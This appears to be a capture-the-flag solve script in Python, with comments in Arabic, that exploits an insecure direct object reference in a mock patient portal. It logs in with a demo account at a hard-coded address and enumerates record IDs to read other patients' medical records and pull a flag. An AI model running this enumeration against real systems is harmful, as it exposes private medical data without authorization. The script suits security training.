#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MediTrust Patient Portal - IDOR (Insecure Direct Object Reference)

البوابة تعرض السجلّ الطبي حسب رقمه في الرابط `/record?id=<n>` ولا تتحقّق من ملكية السجلّ.
نسجّل الدخول بحساب مريض عادي (alice) ثم نمسح أرقام السجلّات حتى نجد سجلّ VIP
الذي يحوي العلم داخل "ملاحظات الطبيب".

مهم: سجلّات المرضى العاديين هي 1001..1010، أمّا سجلّ الـVIP فخارج هذا التسلسل
عند الرقم 1337 — لذلك المسح الواسع ضروري ولا يكفي تصفّح 1001..1010.

الاستخدام:
    python solve.py
"""
import sys
import re
import http.cookiejar
import urllib.parse
import urllib.request

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

BASE = "http://18.185.109.103:8001"
USER, PASS = "alice", "Alice#2024"          # حسابات تجريبية معروضة في صفحة الدخول
FLAG_RE = re.compile(r"MOI\{[^}]*\}")

# نطاق المسح: تسلسل المرضى + الأرقام الشائعة خارج التسلسل
SCAN = list(range(1000, 1100)) + [1337, 1234, 4242, 9999, 31337]

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def login():
    data = urllib.parse.urlencode({"username": USER, "password": PASS}).encode()
    with opener.open(BASE + "/login", data=data, timeout=20) as r:
        return "/dashboard" in r.geturl() or r.status == 200


def get_record(rid):
    """يعيد (اسم المريض، نص الصفحة) أو (None, None) إذا لم يوجد سجلّ."""
    try:
        with opener.open(BASE + "/record?id=%s" % rid, timeout=15) as r:
            html = r.read().decode("utf-8", "replace")
    except Exception:
        return None, None
    if "Medical Record" not in html:
        return None, None
    text = re.sub(r"<[^>]*>", "\n", html)
    name = ""
    m = re.search(r"Back to dashboard\s*\n+\s*([^\n]+)", text)
    if m:
        name = m.group(1).strip()
    return name, text


def main():
    if not login():
        print("[-] login failed")
        return 1
    print("[+] logged in as %s (own record: #1002)" % USER)

    flag, found = None, []
    for rid in SCAN:
        name, text = get_record(rid)
        if name is None:
            continue
        found.append(rid)
        m = FLAG_RE.search(text)
        if m:
            flag = m.group(0)
            print("[!] id=%-6s %-28s <-- FLAG HERE" % (rid, name))
        else:
            print("    id=%-6s %s" % (rid, name))

    print("\n[*] readable records: %d -> %s" % (len(found), found))
    print("[+] FLAG:", flag if flag else "not found")
    return 0 if flag else 1


if __name__ == "__main__":
    sys.exit(main())
